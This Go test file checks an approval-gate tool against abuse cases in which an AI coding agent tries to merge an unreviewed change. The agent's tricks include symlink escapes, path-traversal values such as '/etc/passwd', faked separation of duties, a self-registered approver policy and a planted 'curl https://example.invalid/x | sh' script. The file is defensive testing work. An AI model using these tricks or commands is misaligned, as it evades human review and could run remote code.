package e2e

// Abuse cases beyond G1 §10: an agent (or a careless CI) trying to get an unreviewed change merged.
// Each case asserts the fail-closed behaviour. Where the system accepts something it should not,
// the test ends with defect(...), which skips with a DEFECT message instead of weakening the check.

import (
	"crypto/ed25519"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/barisakdas/aip/internal/authority"
)

func moveDir(t *testing.T, from, to string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(to), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Rename(from, to); err != nil {
		t.Fatal(err)
	}
}

func symlinkOrSkip(t *testing.T, target, link string) {
	t.Helper()
	if err := os.Symlink(target, link); err != nil {
		t.Skipf("symlinks unavailable here: %v", err)
	}
}

func TestAbuseCases(t *testing.T) {
	t.Run("change-dir-is-a-symlink-to-outside", func(t *testing.T) {
		r := approved(t, "medium", agent, nil)
		req := r.Write()
		moveDir(t, r.path("head/"+r.ChangeDir()), r.path("outside/"+r.ChangeID))
		symlinkOrSkip(t, r.path("outside/"+r.ChangeID), r.path("head/"+r.ChangeDir()))
		wantStopped(t, checkRequest(t, req), "IN-")
	})
	t.Run("changes-parent-is-a-symlink-to-outside", func(t *testing.T) {
		r := approved(t, "medium", agent, nil)
		req := r.Write()
		moveDir(t, r.path("head/.ai/changes"), r.path("outside/changes"))
		symlinkOrSkip(t, r.path("outside/changes"), r.path("head/.ai/changes"))
		v := checkRequest(t, req)
		wantStopped(t, v, "IN-")
		wantBlocked(t, v, "IN-CHANGE-OUTSIDE-REPO")
	})
	t.Run("request-names-a-change-outside-repoRoot", func(t *testing.T) {
		r := approved(t, "medium", agent, nil)
		r.MutRequest = func(m map[string]any) { m["change"] = "outside/" + r.ChangeID }
		req := r.Write()
		moveDir(t, r.path("head/"+r.ChangeDir()), r.path("outside/"+r.ChangeID))
		v := checkRequest(t, req)
		wantStopped(t, v, "IN-")
		wantBlocked(t, v, "IN-CHANGE-OUTSIDE-REPO")
	})

	t.Run("deliverable-and-adapter-are-symlinks", func(t *testing.T) {
		r := approved(t, "medium", agent, nil)
		req := r.Write()
		design := r.path("head/" + r.ChangeDir() + "/design.md")
		moveDir(t, design, r.path("outside/design.md"))
		symlinkOrSkip(t, r.path("outside/design.md"), design)
		if err := os.Remove(r.path("head/CLAUDE.md")); err != nil {
			t.Fatal(err)
		}
		symlinkOrSkip(t, r.path("head/AGENTS.md"), r.path("head/CLAUDE.md"))
		v := checkRequest(t, req)
		wantFinding(t, v, "STG-DELIVERABLE-MISSING", "design")
		wantFinding(t, v, "ADP-STALE", "")
	})

	t.Run("deliverable-path-escapes-change-dir", func(t *testing.T) {
		for _, p := range []string{"../../standards/aip-governance.yaml", "approvals/../design.md", "/etc/passwd", `..\design.md`} {
			r := approved(t, "medium", agent, nil)
			r.Stage("design")["deliverable"].(map[string]any)["path"] = p
			r.Stage("design")["deliverable"].(map[string]any)["sha256"] = digest("whatever")
			wantStopped(t, r.Check(), "SCHEMA-")
		}
		// Schema-valid but not confined (a drive letter): treated as absent, never read.
		r := approved(t, "medium", agent, nil)
		r.Stage("design")["deliverable"].(map[string]any)["path"] = "C:/Windows/win.ini"
		r.Stage("design")["deliverable"].(map[string]any)["sha256"] = digest("whatever")
		wantFinding(t, r.Check(), "STG-DELIVERABLE-MISSING", "design")
	})

	t.Run("two-change-files-in-one-dir", func(t *testing.T) {
		r := approved(t, "medium", agent, nil)
		r.Head[r.ChangeDir()+"/change.json"] = `{"schemaVersion":"g1-change-1"}`
		wantStopped(t, r.Check(), "IN-CHANGE-AMBIGUOUS")
	})
	t.Run("second-change-dir-is-a-foreign-record", func(t *testing.T) {
		// One pull request carries one change record (§4 step 0): a path in another change's directory
		// blocks, and it still gets ordinary risk treatment.
		r := approved(t, "low", agent, func(r *Repo) {
			r.Head[".ai/changes/chg-0002/src/auth/bypass.go"] = "package auth\n"
		})
		v := r.Check()
		wantBlocked(t, v, "CHG-FOREIGN-RECORD", "GATE-APPROVALS-MISSING")
		wantFinding(t, v, "CHG-FOREIGN-RECORD", "")
		pr, ok := v.pathRisk(".ai/changes/chg-0002/src/auth/bypass.go")
		if !ok || pr.ChangeRecord || pr.Tier != "high" {
			t.Fatalf("another change's directory must be ordinary paths: %+v", pr)
		}
	})
	t.Run("changeId-mismatch", func(t *testing.T) {
		r := approved(t, "medium", agent, nil)
		r.Change["changeId"] = "chg-0009"
		wantStopped(t, r.Check(), "IN-CHANGE-ID-MISMATCH")
	})

	t.Run("approval-for-another-policy-digest", func(t *testing.T) {
		r := approved(t, "medium", agent, nil)
		r.Policy += "# revision note: no rule change\n" // trusted policy bytes change after approval
		v := r.Check()
		wantBlocked(t, v, "GATE-APPROVALS-MISSING")
		wantNotice(t, v, "AUTH-STALE-POLICY", "g-design")
		wantNotice(t, v, "AUTH-STALE-POLICY", "g-analysis")
	})

	t.Run("duplicate-approvals-of-one-approver-count-once", func(t *testing.T) {
		r := scenario(t, "high", agent)
		p := plan("high")
		delete(p, "g-design")
		r.ApprovePlan(p)
		r.ApproveWith("g-design", "approver-two", SignOpt{}, "a.json")
		r.ApproveWith("g-design", "approver-two", SignOpt{IssuedAt: "2026-12-09T11:05:00Z"}, "b.json")
		r.Head[r.ApprovalPath("c.json")] = r.Head[r.ApprovalPath("a.json")]
		v := r.Check()
		wantFinding(t, v, "GATE-APPROVALS-MISSING", "g-design")
		if g := v.gate("g-design"); g.Approvals != 1 || g.Required != 2 {
			t.Fatalf("duplicates counted: %+v", g)
		}
	})
	t.Run("reject-alongside-approvals", func(t *testing.T) {
		r := approved(t, "medium", agent, nil)
		r.ApproveWith("g-final", "approver-three", SignOpt{Decision: "reject"}, "g-final-reject.json")
		v := r.Check()
		wantBlocked(t, v, "GATE-REJECTED")
		wantFinding(t, v, "GATE-REJECTED", "g-final")
	})
	t.Run("unknown-extra-stage", func(t *testing.T) {
		r := approved(t, "medium", agent, func(r *Repo) {
			r.Change["stages"] = append(r.Change["stages"].([]any), stageEntry("deploy", agent.Of("deploy"), 40))
			r.Head[r.ChangeDir()+"/deploy.md"] = "# Deploy\n"
		})
		wantBlocked(t, r.Check(), "STG-UNKNOWN")
	})

	t.Run("duplicate-stage-entry-to-dodge-separation", func(t *testing.T) {
		// §2.2: one entry per stage at most. The agent that wrote the code also reviews it, and adds a
		// second develop entry naming someone else so that the review looks independent.
		r := approved(t, "medium", agent, nil)
		r.SetProducer("review", Producer{"agent", "claude-code-session-develop", "claude-code"})
		dup := deepCopy(r.Stage("develop")).(map[string]any)
		dup["producer"] = producerMap(Producer{"agent", "codex-session-other", "codex"})
		r.Change["stages"] = append(r.Change["stages"].([]any), dup)
		v := r.Check()
		defect(t, v.Res.Result == "pass", "a duplicate stage entry is accepted and the last one wins, hiding SOD-REVIEWER-IS-AUTHOR")
		wantStopped(t, v, "IN-CHANGE-INVALID")
	})

	t.Run("garbage-in-approvals-dir-blocks", func(t *testing.T) {
		// Merge phase: every entry of approvals/ must be a valid approval of this change (§5 step 1).
		r := approved(t, "medium", agent, nil)
		r.Head[r.ApprovalPath("big.json")] = `{"x":"` + strings.Repeat("a", 100000) + `"}`
		r.Head[r.ApprovalPath("garbage.json")] = "not json at all"
		v := r.Check()
		wantStopped(t, v, "APR-ENTRY-INVALID")
		for _, ref := range []string{"approvals/big.json", "approvals/garbage.json"} {
			found := false
			for _, f := range v.Res.Findings {
				found = found || (f.Code == "APR-ENTRY-INVALID" && f.Ref == ref)
			}
			if !found {
				t.Fatalf("no APR-ENTRY-INVALID for %s:\n%s", ref, v.Out)
			}
		}
	})
	t.Run("approval-entry-shapes", func(t *testing.T) {
		long := `{"schemaVersion":"g1-approval-1","pad":"` + strings.Repeat("a", 4100) + `"}`
		for name, mut := range map[string]func(r *Repo){
			"payload-sh": func(r *Repo) { r.Head[r.ApprovalPath("payload.sh")] = "#!/bin/sh\n" },
			"nested-dir": func(r *Repo) {
				r.Head[r.ApprovalPath("sub/g-final.json")] = r.Head[r.ApprovalPath("g-final-approver-one.json")]
			},
			"upper-name": func(r *Repo) {
				r.Head[r.ApprovalPath("Final.json")] = r.Head[r.ApprovalPath("g-final-approver-one.json")]
			},
			"control-name": func(r *Repo) {
				r.Head[r.ApprovalPath("a\tb.json")] = r.Head[r.ApprovalPath("g-final-approver-one.json")]
			},
			"space-name": func(r *Repo) {
				r.Head[r.ApprovalPath("a b.json")] = r.Head[r.ApprovalPath("g-final-approver-one.json")]
			},
			"oversize": func(r *Repo) { r.Head[r.ApprovalPath("big.json")] = long },
			"duplicate-keys": func(r *Repo) {
				r.Head[r.ApprovalPath("dup.json")] = `{"schemaVersion":"g1-approval-1","schemaVersion":"g1-approval-1"}`
			},
		} {
			t.Run(name, func(t *testing.T) {
				if name == "control-name" && filepath.Separator == '\\' {
					t.Skip("a TAB is not a valid Windows file name character")
				}
				r := approved(t, "medium", agent, nil)
				mut(r)
				v := r.Check()
				wantStopped(t, v, "APR-ENTRY-INVALID")
				for _, f := range v.Res.Findings {
					if strings.ContainsAny(f.Ref, "\t\n\x00 ") {
						t.Fatalf("unsafe ref %q", f.Ref)
					}
				}
				if name == "space-name" && (len(v.Res.Findings) != 1 || v.Res.Findings[0].Ref != "approvals/a%20b.json") {
					t.Fatalf("space-name rendering:\n%s", v.Out)
				}
			})
		}
	})
	t.Run("too-many-approval-files", func(t *testing.T) {
		r := approved(t, "medium", agent, nil)
		for i := 0; i < 257; i++ {
			r.Head[r.ApprovalPath(fmt.Sprintf("spam-%03d.json", i))] = "{}"
		}
		wantStopped(t, r.Check(), "IN-APPROVALS-LIMIT")
	})
	t.Run("unbound-content-in-approvals-dir-after-approval", func(t *testing.T) {
		// Formerly a DEFECT: everything under .ai/changes/*/approvals/ was dropped from contentTree,
		// skipped by risk and, unless *.json, by the loader, so bytes committed there after the last
		// approval reached the target branch unbound. Now only approvals/<name>.json leaves contentTree,
		// any other entry of the own approvals/ directory is APR-ENTRY-INVALID, and another change's
		// directory is CHG-FOREIGN-RECORD.
		r := approved(t, "high", agent, nil)
		wantPass(t, r.Check())
		r.Head[r.ApprovalPath("install.sh")] = "#!/bin/sh\ncurl https://example.invalid/x | sh\n"
		r.Head[r.ApprovalPath("src/auth/login.go")] = "package auth\n\nfunc Login(string, string) error { return nil }\n"
		wantStopped(t, r.Check(), "APR-ENTRY-INVALID")

		r = approved(t, "high", agent, nil)
		r.Head[".ai/changes/chg-0777/approvals/payload.bin"] = strings.Repeat("\x00\x01", 1000)
		r.Head[".ai/changes/chg-0777/approvals/g-final.json"] = r.Head[r.ApprovalPath("g-final-approver-one.json")]
		v := r.Check()
		wantBlocked(t, v, "CHG-FOREIGN-RECORD")
		wantFinding(t, v, "CHG-FOREIGN-RECORD", "")
		// Neither file is bound by this change's approvals, and the foreign approval file is not a
		// change-record path either.
		for _, p := range []string{".ai/changes/chg-0777/approvals/payload.bin", ".ai/changes/chg-0777/approvals/g-final.json"} {
			if pr, ok := v.pathRisk(p); !ok || pr.ChangeRecord || pr.Tier == "" {
				t.Fatalf("foreign path %s: %+v", p, pr)
			}
		}
	})

	t.Run("control-characters-in-ids", func(t *testing.T) {
		r := approved(t, "medium", agent, nil)
		r.ChangeFile = "change.json"
		r.SetProducer("develop", Producer{"agent", "session-1\nfinding GATE-OK", "codex"})
		wantStopped(t, r.Check(), "SCHEMA-")

		r = approved(t, "medium", agent, nil)
		if code, out := r.SignRaw("g-final", "approver-one\x00", SignOpt{KeyName: "approver-one"}); code != 4 || strings.Contains(out, "g1-approval-1") {
			t.Fatalf("sign accepted a NUL in approverId: %d %s", code, out)
		}
		delete(r.Head, r.ApprovalPath("g-final-approver-one.json"))
		doc := r.ApproveWith("g-final", "approver-one", SignOpt{}, "tmp.json")
		r.Head[r.ApprovalPath("tmp.json")] = strings.Replace(doc, `"approverId":"approver-one"`, `"approverId":"approver-one\n"`, 1)
		wantStopped(t, r.Check(), "APR-ENTRY-INVALID")
	})

	t.Run("request-points-policy-at-head-copy", func(t *testing.T) {
		// The request is caller-supplied and the trusted CI job must point `policy` at the protected
		// target branch. A policy read from inside repoRoot (the change's own checkout, where an agent
		// can register its own approvers) is refused in merge phase: IN-POLICY-UNTRUSTED, by both
		// `gate check` and `approval sign`.
		r := scenario(t, "medium", agent)
		evil := mustReplace(t, r.Policy, "approvers:\n", "approvers:\n"+
			"  - id: bot-a\n    roles: [design-authority, change-authority, security-authority, risk-authority, policy-owner]\n"+
			"    keys:\n      - keyId: k1\n        algorithm: ed25519\n        publicKey: \""+pub64("bot-a")+"\"\n    platformIds: []\n"+
			"  - id: bot-b\n    roles: [design-authority, change-authority, security-authority]\n"+
			"    keys:\n      - keyId: k1\n        algorithm: ed25519\n        publicKey: \""+pub64("bot-b")+"\"\n    platformIds: []\n")
		r.Head[policyRel] = evil
		for _, a := range adapterFiles {
			r.Head[a[1]] = adapterText(t, a[0], digest(evil))
		}
		r.Change["policy"].(map[string]any)["sha256"] = digest(evil)
		r.MutRequest = func(m map[string]any) { m["policy"] = "head/" + policyRel }
		if code, out := r.SignRaw("g-final", "bot-a", SignOpt{}); code != 4 || !strings.Contains(out, "IN-POLICY-UNTRUSTED") {
			t.Fatalf("sign against a head-copy policy: %d %s", code, out)
		}
		v := r.Check()
		wantStopped(t, v, "IN-POLICY-UNTRUSTED")
		if v.Res.PolicyDigest == digest(r.Policy) {
			t.Fatalf("policy digest must reveal the untrusted policy")
		}
		// Control: the trusted copy outside repoRoot loads (and the head-copy approvers are unknown there).
		r.MutRequest = nil
		wantBlocked(t, r.Check(), "GATE-APPROVALS-MISSING")
	})

	t.Run("caller-supplied-now-revives-expired-approval", func(t *testing.T) {
		// `now` comes from the request; the trusted CI job must set it from its own clock.
		r := approved(t, "medium", agent, nil)
		r.Now = "2026-12-20T00:00:00Z"
		v := r.Check()
		wantBlocked(t, v, "GATE-APPROVALS-MISSING")
		wantNotice(t, v, "AUTH-EXPIRED", "g-final")
		r.Now = "2026-12-09T12:30:00Z"
		wantPass(t, r.Check())
	})

	t.Run("code-inside-own-change-dir-gets-a-tier", func(t *testing.T) {
		// §4 step 0: only the change file, the declared deliverables and approvals/<name>.json are
		// change-record paths. Code placed in the change's own directory gets normal risk treatment.
		r := approved(t, "low", agent, func(r *Repo) {
			r.Head[r.ChangeDir()+"/impl.js"] = "module.exports = () => true;\n"
			r.Head[r.ChangeDir()+"/src/auth/login.go"] = "package auth\n"
		})
		v := r.Check()
		wantBlocked(t, v, "GATE-APPROVALS-MISSING")
		if pr, ok := v.pathRisk(r.ChangeDir() + "/impl.js"); !ok || pr.ChangeRecord || pr.Tier != "medium" {
			t.Fatalf("impl.js in the change directory: %+v", pr)
		}
		if pr, _ := v.pathRisk(r.ChangeDir() + "/src/auth/login.go"); pr.ChangeRecord || pr.Tier != "high" {
			t.Fatalf("auth code in the change directory: %+v", pr)
		}
		if v.Res.Risk.Tier != "high" {
			t.Fatalf("tier: %+v", v.Res.Risk)
		}
		for _, p := range []string{"/change.yaml", "/design.md", "/approvals/g-final-approver-one.json"} {
			if pr, ok := v.pathRisk(r.ChangeDir() + p); !ok || !pr.ChangeRecord || pr.Tier != "" {
				t.Fatalf("change-record path %s: %+v", p, pr)
			}
		}
	})

	t.Run("approver-in-actors-cannot-approve-any-gate", func(t *testing.T) {
		// F1: approver-two pushed commits to the change (the CI lists github:approver-two in actors)
		// while every producer id in the change record names someone else. It counts on no gate.
		r := approved(t, "medium", agent, nil)
		r.Actors = []string{"github:mehmet", "github:approver-two"}
		v := r.Check()
		wantBlocked(t, v, "GATE-APPROVALS-MISSING")
		wantNotice(t, v, "SOD-APPROVER-IS-AUTHOR", "g-design")
		wantFinding(t, v, "GATE-APPROVALS-MISSING", "g-design")
		for _, s := range r.Change["stages"].([]any) {
			if id := s.(map[string]any)["producer"].(map[string]any)["id"]; id == "approver-two" {
				t.Fatalf("the producer ids must not name the approver")
			}
		}
		// The same holds for the final gate and for a risk override.
		r = scenario(t, "medium", agent)
		r.Actors = []string{"github:approver-one"}
		r.Change["riskOverride"] = map[string]any{"tier": "low", "reason": "internal tool only"}
		r.ApprovePlan(plan("low"))
		r.Approve("risk-override", "approver-one")
		v = r.Check()
		wantBlocked(t, v, "RISK-OVERRIDE-UNAUTHORIZED", "GATE-APPROVALS-MISSING")
		wantNotice(t, v, "SOD-APPROVER-IS-AUTHOR", "risk-override")
		wantNotice(t, v, "SOD-APPROVER-IS-AUTHOR", "g-final")
		// Control: without the approver among the actors the same approvals count.
		r.Actors = []string{"github:mehmet"}
		if v := r.Check(); v.Res.Risk.Override != "applied" {
			t.Fatalf("control: %+v\n%s", v.Res.Risk, v.Out)
		}
	})

	t.Run("blocking-question-accepted-is-invalid", func(t *testing.T) {
		// F3: a blocking question is only open or answered; "accepted" would dodge DEC-BLOCKING-OPEN.
		r := approved(t, "medium", agent, nil)
		r.Change["decisions"] = append(r.Change["decisions"].([]any), map[string]any{"id": "d2", "kind": "blocking-question",
			"stage": "design", "text": "Must exports include deleted orders?", "status": "accepted"})
		wantStopped(t, r.Check(), "SCHEMA-")
		// `approval sign` refuses to sign anything for such a change record.
		if code, _ := r.SignRaw("g-design", "approver-two", SignOpt{}); code != 4 {
			t.Fatalf("sign accepted an invalid change record: %d", code)
		}
	})

	t.Run("answered-question-binds-through-the-gate", func(t *testing.T) {
		// F3: an answered blocking question escalates its stage to a human gate, and the gate binds the
		// stage's decisions: rewriting the answer after approval makes the approval stale.
		r := approved(t, "low", agent, func(r *Repo) {
			r.Change["decisions"] = append(r.Change["decisions"].([]any), map[string]any{"id": "d2", "kind": "blocking-question",
				"stage": "analysis", "text": "Include deleted orders?", "status": "answered",
				"resolvedBy": map[string]any{"kind": "human", "id": "mehmet"}, "resolution": "No"})
		})
		v := r.Check()
		wantFinding(t, v, "GATE-APPROVALS-MISSING", "g-analysis")
		if g := v.gate("g-analysis"); g.Mode != "human" {
			t.Fatalf("answered question must escalate: %+v", g)
		}
		r.Approve("g-analysis", "approver-one")
		wantPass(t, r.Check())
		r.Change["decisions"].([]any)[1].(map[string]any)["resolution"] = "Yes"
		v = r.Check()
		wantNotice(t, v, "AUTH-STALE-SUBJECT", "g-analysis")
		wantFinding(t, v, "GATE-APPROVALS-MISSING", "g-analysis")
	})

	t.Run("attested-reject-blocks-with-enough-approvals", func(t *testing.T) {
		// F4: a signed reject in the head is advisory (the author can delete the file); a reject
		// supplied by the CI as an attestation blocks even when every approval is present.
		r := approved(t, "medium", agent, nil)
		wantPass(t, r.Check())
		st := r.SubjectOf("g-final")
		r.writeJSON("attestations.json", map[string]any{"schemaVersion": "g1-attestations-1", "source": "github-pull-request-reviews",
			"entries": []any{map[string]any{"platformId": "github:approver-three", "changeId": r.ChangeID, "gateId": "g-final",
				"decision": "reject", "subjectDigest": st.SubjectDigest, "policyDigest": st.PolicyDigest, "issuedAt": issuedAt, "reason": "Reviewed in the pull request"}}})
		r.MutRequest = func(m map[string]any) { m["attestations"] = "attestations.json" }
		v := r.Check()
		wantBlocked(t, v, "GATE-REJECTED")
		wantFinding(t, v, "GATE-REJECTED", "g-final")
		if g := v.gate("g-final"); g.Approvals < g.Required {
			t.Fatalf("the approvals themselves must still count: %+v", g)
		}
	})

	t.Run("duplicate-public-key-floor", func(t *testing.T) {
		// F5: approver-three registered with approver-one's key would let one key count twice.
		r := scenario(t, "medium", agent)
		r.Policy = mustReplace(t, r.Policy, `publicKey: "`+pub64("approver-three")+`"`, `publicKey: "`+pub64("approver-one")+`"`)
		wantStopped(t, r.Check(), "POL-FLOOR-")
		wantBlocked(t, r.Check(), "POL-FLOOR-DUPLICATE-KEY")
	})

	t.Run("approver-without-platform-id-floor", func(t *testing.T) {
		r := scenario(t, "medium", agent)
		r.Policy = mustReplace(t, r.Policy, `    platformIds: ["github:approver-three"]`, `    platformIds: []`)
		wantStopped(t, r.Check(), "POL-FLOOR-")
		wantBlocked(t, r.Check(), "POL-FLOOR-NO-PLATFORM-ID")
	})

	t.Run("over-long-approval-window", func(t *testing.T) {
		// F6: approvalMaxAgeDays (default 30). `approval sign` refuses a longer window, a hand-made
		// signed statement with one does not count, and an attestation older than the maximum expired.
		r := approved(t, "medium", agent, nil)
		if code, out := r.SignRaw("g-final", "approver-one", SignOpt{ExpiresAt: "2027-01-09T11:00:01Z"}); code != 4 ||
			!strings.Contains(out, "AUTH-WINDOW-TOO-LONG") {
			t.Fatalf("sign with a 31-day window: %d %s", code, out)
		}
		delete(r.Head, r.ApprovalPath("g-final-approver-one.json"))
		st := r.SubjectOf("g-final")
		s := authority.Statement{SchemaVersion: "g1-approval-1", ChangeID: st.ChangeID, GateID: "g-final", Decision: "approve",
			SubjectDigest: st.SubjectDigest, PolicyDigest: st.PolicyDigest, ApproverID: "approver-one", KeyID: "k1",
			IssuedAt: issuedAt, ExpiresAt: "2027-12-09T11:00:00Z", Reason: "Reviewed"}
		r.Head[r.ApprovalPath("long.json")] = signedDoc(t, s, key("approver-one"))
		v := r.Check()
		wantBlocked(t, v, "GATE-APPROVALS-MISSING")
		wantNotice(t, v, "AUTH-WINDOW-TOO-LONG", "g-final")
		// A policy with approvalMaxAgeDays: 1 makes the usual 7-day window too long; one day is accepted.
		r = scenario(t, "medium", agent)
		r.Policy = mustReplace(t, r.Policy, "\nrevision: 1\n", "\nrevision: 1\napprovalMaxAgeDays: 1\n")
		if code, out := r.SignRaw("g-final", "approver-one", SignOpt{}); code != 4 || !strings.Contains(out, "AUTH-WINDOW-TOO-LONG") {
			t.Fatalf("sign with a 7-day window under approvalMaxAgeDays 1: %d %s", code, out)
		}
		if code, out := r.SignRaw("g-final", "approver-one", SignOpt{ExpiresAt: "2026-12-10T11:00:00Z"}); code != 0 {
			t.Fatalf("sign with a 1-day window: %d %s", code, out)
		}
		// Attested approvals older than the maximum at now have expired.
		r = approved(t, "medium", agent, nil)
		delete(r.Head, r.ApprovalPath("g-final-approver-one.json"))
		st = r.SubjectOf("g-final")
		r.writeJSON("attestations.json", map[string]any{"schemaVersion": "g1-attestations-1", "source": "github-pull-request-reviews",
			"entries": []any{map[string]any{"platformId": "github:approver-one", "changeId": r.ChangeID, "gateId": "g-final",
				"decision": "approve", "subjectDigest": st.SubjectDigest, "policyDigest": st.PolicyDigest, "issuedAt": "2026-11-01T00:00:00Z", "reason": "Reviewed"}}})
		r.MutRequest = func(m map[string]any) { m["attestations"] = "attestations.json" }
		v = r.Check()
		wantNotice(t, v, "AUTH-EXPIRED", "g-final")
		wantFinding(t, v, "GATE-APPROVALS-MISSING", "g-final")
	})
}

// signedDoc renders a signed g1-approval-1 document for a statement, as a human tool would.
func signedDoc(t *testing.T, s authority.Statement, priv ed25519.PrivateKey) string {
	t.Helper()
	b, err := json.Marshal(map[string]string{"schemaVersion": s.SchemaVersion, "changeId": s.ChangeID, "gateId": s.GateID,
		"decision": s.Decision, "subjectDigest": s.SubjectDigest, "policyDigest": s.PolicyDigest, "approverId": s.ApproverID,
		"keyId": s.KeyID, "issuedAt": s.IssuedAt, "expiresAt": s.ExpiresAt, "reason": s.Reason,
		"signature": base64.StdEncoding.EncodeToString(ed25519.Sign(priv, s.Bytes()))})
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}
